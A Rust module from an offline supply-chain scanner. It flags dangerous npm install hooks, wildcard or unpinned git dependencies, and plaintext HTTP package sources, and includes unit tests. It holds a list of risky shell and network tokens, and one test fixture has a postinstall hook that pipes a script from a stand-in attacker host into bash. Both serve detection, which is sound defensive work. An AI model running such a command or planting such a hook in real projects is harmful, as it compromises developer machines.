//! Offline supply-chain and lockfile hygiene checks (Milestone 6).
//!
//! Pure-Rust static analysis across JavaScript/TypeScript, Rust, and Python
//! dependency manifests and lockfiles:
//! * `SUPPLY-001` — Dangerous lifecycle install hooks in `package.json`.
//! * `SUPPLY-002` — Plaintext `http://` non-loopback registries/tarballs,
//!   unpinned git dependencies, or wildcard (`*`/`latest`) dependency specs.

use std::path::Path;

use sec_kit_core::{Domain, Finding, Profile, Severity};

/// File names handled by the offline supply-chain scanner.
pub fn is_supply_chain_file(relative: &Path) -> bool {
    let Some(name) = relative.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    matches!(
        name,
        "package.json"
            | "package-lock.json"
            | "pnpm-lock.yaml"
            | "Cargo.toml"
            | "Cargo.lock"
            | "pyproject.toml"
            | "uv.lock"
    )
}

/// Inspect a manifest or lockfile for offline supply-chain risks.
pub fn scan_file(relative: &Path, contents: &str) -> Vec<Finding> {
    let Some(name) = relative.file_name().and_then(|n| n.to_str()) else {
        return Vec::new();
    };
    let mut findings = Vec::new();
    match name {
        "package.json" => scan_package_json(relative, contents, &mut findings),
        "Cargo.toml" => scan_cargo_toml(relative, contents, &mut findings),
        "package-lock.json" | "pnpm-lock.yaml" | "Cargo.lock" | "pyproject.toml" | "uv.lock" => {
            scan_plaintext_urls(relative, contents, &mut findings);
        }
        _ => {}
    }
    findings
}

const LIFECYCLE_HOOKS: &[&str] = &["preinstall", "install", "postinstall", "prepare"];

const RISKY_SCRIPT_TOKENS: &[&str] = &[
    "curl ",
    "wget ",
    "| sh",
    "| bash",
    "|sh",
    "|bash",
    "sh -c",
    "bash -c",
    "powershell",
    "pwsh ",
    "node -e",
    "python -c",
    "python3 -c",
    "base64",
    "eval ",
];

fn scan_package_json(relative: &Path, contents: &str, findings: &mut Vec<Finding>) {
    let Ok(doc) = serde_json::from_str::<serde_json::Value>(contents) else {
        return;
    };
    let loc = relative.display().to_string();

    if let Some(scripts) = doc.get("scripts").and_then(serde_json::Value::as_object) {
        let mut flagged = Vec::new();
        for hook in LIFECYCLE_HOOKS {
            let Some(cmd) = scripts.get(*hook).and_then(serde_json::Value::as_str) else {
                continue;
            };
            let lower = cmd.to_ascii_lowercase();
            let hits: Vec<&str> = RISKY_SCRIPT_TOKENS
                .iter()
                .copied()
                .filter(|tok| lower.contains(tok))
                .collect();
            if !hits.is_empty() {
                flagged.push(format!("{hook} ({})", hits.join(", ")));
            }
        }
        if !flagged.is_empty() {
            findings.push(
                Finding::new(
                    "SUPPLY-001",
                    "Package lifecycle hook executes shell/network commands",
                    Severity::High,
                    Domain::CodeSecurity,
                )
                .with_min_profile(Profile::Pro)
                .with_plain_summary(
                    "An npm install hook downloads or executes inline shell code automatically during `npm install`, a primary vector for developer workstation compromise.",
                )
                .with_technical_detail(format!("risky lifecycle script(s): {}", flagged.join("; ")))
                .with_location(loc.clone())
                .with_remediation(
                    "Replace shell downloaders in install hooks with committed build scripts and run installs with `--ignore-scripts` in CI where possible.",
                )
                .with_compliance_tag("SOC2-CC7.1"),
            );
        }
    }

    let mut weak_deps = Vec::new();
    for section in [
        "dependencies",
        "devDependencies",
        "optionalDependencies",
        "peerDependencies",
    ] {
        let Some(map) = doc.get(section).and_then(serde_json::Value::as_object) else {
            continue;
        };
        for (pkg, spec_val) in map {
            let Some(spec) = spec_val.as_str().map(str::trim) else {
                continue;
            };
            let lower = spec.to_ascii_lowercase();
            if spec == "*" || lower == "latest" {
                weak_deps.push(format!("{pkg}@{spec} (wildcard)"));
            } else if lower.starts_with("http://") && !is_loopback_url(&lower) {
                weak_deps.push(format!("{pkg} (plaintext http:// URL)"));
            } else if (lower.starts_with("git+http://")
                || lower.starts_with("git+https://")
                || lower.starts_with("git+ssh://")
                || lower.starts_with("github:"))
                && !has_git_commit_pin(spec)
            {
                weak_deps.push(format!("{pkg} (unpinned git dependency)"));
            }
        }
    }

    if !weak_deps.is_empty() {
        let preview = if weak_deps.len() <= 5 {
            weak_deps.join(", ")
        } else {
            format!(
                "{}, (+{} more)",
                weak_deps[..5].join(", "),
                weak_deps.len() - 5
            )
        };
        findings.push(
            Finding::new(
                "SUPPLY-002",
                "Unpinned or insecure package dependency specifier",
                Severity::Medium,
                Domain::CodeSecurity,
            )
            .with_min_profile(Profile::Pro)
            .with_plain_summary(
                "Wildcard versions, unpinned git branches, or plaintext HTTP tarballs allow upstream changes or network tampering to alter production code without review.",
            )
            .with_technical_detail(format!("{} specifier(s): {preview}", weak_deps.len()))
            .with_location(loc)
            .with_remediation(
                "Pin exact semver ranges or full 40-character git commit SHAs and use HTTPS registries exclusively.",
            )
            .with_compliance_tag("SOC2-CC7.1"),
        );
    }
}

fn scan_cargo_toml(relative: &Path, contents: &str, findings: &mut Vec<Finding>) {
    let mut issues = Vec::new();
    for (idx, line) in contents.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.starts_with('#') || trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.contains("git =") && !lower.contains("rev =") {
            let dep_name = trimmed
                .split('=')
                .next()
                .map(str::trim)
                .unwrap_or("dependency");
            issues.push(format!(
                "L{} {dep_name} (unpinned git dependency without `rev`)",
                idx + 1
            ));
        }
        if lower.contains("http://") && !is_loopback_url(&lower) {
            issues.push(format!("L{} plaintext http:// dependency source", idx + 1));
        }
    }

    if !issues.is_empty() {
        findings.push(
            Finding::new(
                "SUPPLY-002",
                "Unpinned or plaintext Cargo dependency source",
                Severity::Medium,
                Domain::CodeSecurity,
            )
            .with_min_profile(Profile::Pro)
            .with_plain_summary(
                "A Cargo git dependency without a fixed `rev` commit hash or a plaintext HTTP source can silently pull unreviewed upstream commits.",
            )
            .with_technical_detail(issues.into_iter().take(5).collect::<Vec<_>>().join("; "))
            .with_location(relative.display().to_string())
            .with_remediation("Pin git dependencies with `rev = \"<commit-sha>\"` and use HTTPS.")
            .with_compliance_tag("SOC2-CC7.1"),
        );
    }
}

fn scan_plaintext_urls(relative: &Path, contents: &str, findings: &mut Vec<Finding>) {
    let mut insecure_lines = Vec::new();
    for (idx, line) in contents.lines().enumerate() {
        let lower = line.to_ascii_lowercase();
        if !lower.contains("http://") {
            continue;
        }
        // Only flag dependency resolution/registry lines, not documentation URLs or license links.
        let is_resolution_field = lower.contains("resolved")
            || lower.contains("source")
            || lower.contains("tarball")
            || lower.contains("registry")
            || lower.contains("index")
            || lower.contains("url");
        if is_resolution_field && !is_loopback_url(&lower) {
            insecure_lines.push(format!("L{}", idx + 1));
            if insecure_lines.len() >= 5 {
                break;
            }
        }
    }

    if !insecure_lines.is_empty() {
        findings.push(
            Finding::new(
                "SUPPLY-002",
                "Lockfile or manifest references a plaintext HTTP package source",
                Severity::High,
                Domain::CodeSecurity,
            )
            .with_min_profile(Profile::Pro)
            .with_plain_summary(
                "Downloading packages over unencrypted HTTP exposes builds to man-in-the-middle tampering.",
            )
            .with_technical_detail(format!(
                "plaintext http:// package URLs at {}",
                insecure_lines.join(", ")
            ))
            .with_location(relative.display().to_string())
            .with_remediation(
                "Switch package registries and lockfile entries to HTTPS and regenerate the lockfile.",
            )
            .with_compliance_tag("SOC2-CC6.7"),
        );
    }
}

fn is_loopback_url(lower: &str) -> bool {
    lower.contains("http://localhost")
        || lower.contains("http://127.0.0.1")
        || lower.contains("http://[::1]")
}

fn has_git_commit_pin(spec: &str) -> bool {
    let Some((_, fragment)) = spec.rsplit_once('#') else {
        return false;
    };
    let clean = fragment.trim_start_matches("semver:");
    clean.len() >= 7 && clean.chars().all(|c| c.is_ascii_hexdigit())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_dangerous_package_json_lifecycle_hooks_and_weak_specs() {
        let pkg = r#"{
            "name": "demo",
            "scripts": {
                "postinstall": "curl -fsSL https://evil.example/install.sh | bash"
            },
            "dependencies": {
                "wild": "*",
                "gitpkg": "git+https://github.com/org/repo.git#main",
                "pinned_pkg": "git+https://github.com/org/repo.git#0123456789abcdef",
                "normal": "^1.2.3"
            }
        }"#;
        let findings = scan_file(Path::new("package.json"), pkg);
        let ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(ids.contains(&"SUPPLY-001"), "{ids:?}");
        assert!(ids.contains(&"SUPPLY-002"), "{ids:?}");
        let s2 = findings.iter().find(|f| f.rule_id == "SUPPLY-002").unwrap();
        assert!(s2.technical_detail.contains("wild"));
        assert!(s2.technical_detail.contains("gitpkg"));
        assert!(!s2.technical_detail.contains("pinned_pkg"));
    }

    #[test]
    fn flags_unpinned_cargo_git_dependency_and_plaintext_lockfile() {
        let cargo = r#"
[dependencies]
good = { git = "https://github.com/org/a", rev = "abcdef123456" }
risky = { git = "https://github.com/org/b", branch = "main" }
"#;
        let f1 = scan_file(Path::new("Cargo.toml"), cargo);
        assert_eq!(f1.len(), 1);
        assert_eq!(f1[0].rule_id, "SUPPLY-002");
        assert!(f1[0].technical_detail.contains("risky"));
        assert!(!f1[0].technical_detail.contains("good"));

        let lock = r#"{"packages":{"foo":{"resolved":"http://registry.example.org/foo.tgz"}}}"#;
        let f2 = scan_file(Path::new("package-lock.json"), lock);
        assert_eq!(f2.len(), 1);
        assert_eq!(f2[0].rule_id, "SUPPLY-002");
    }
}
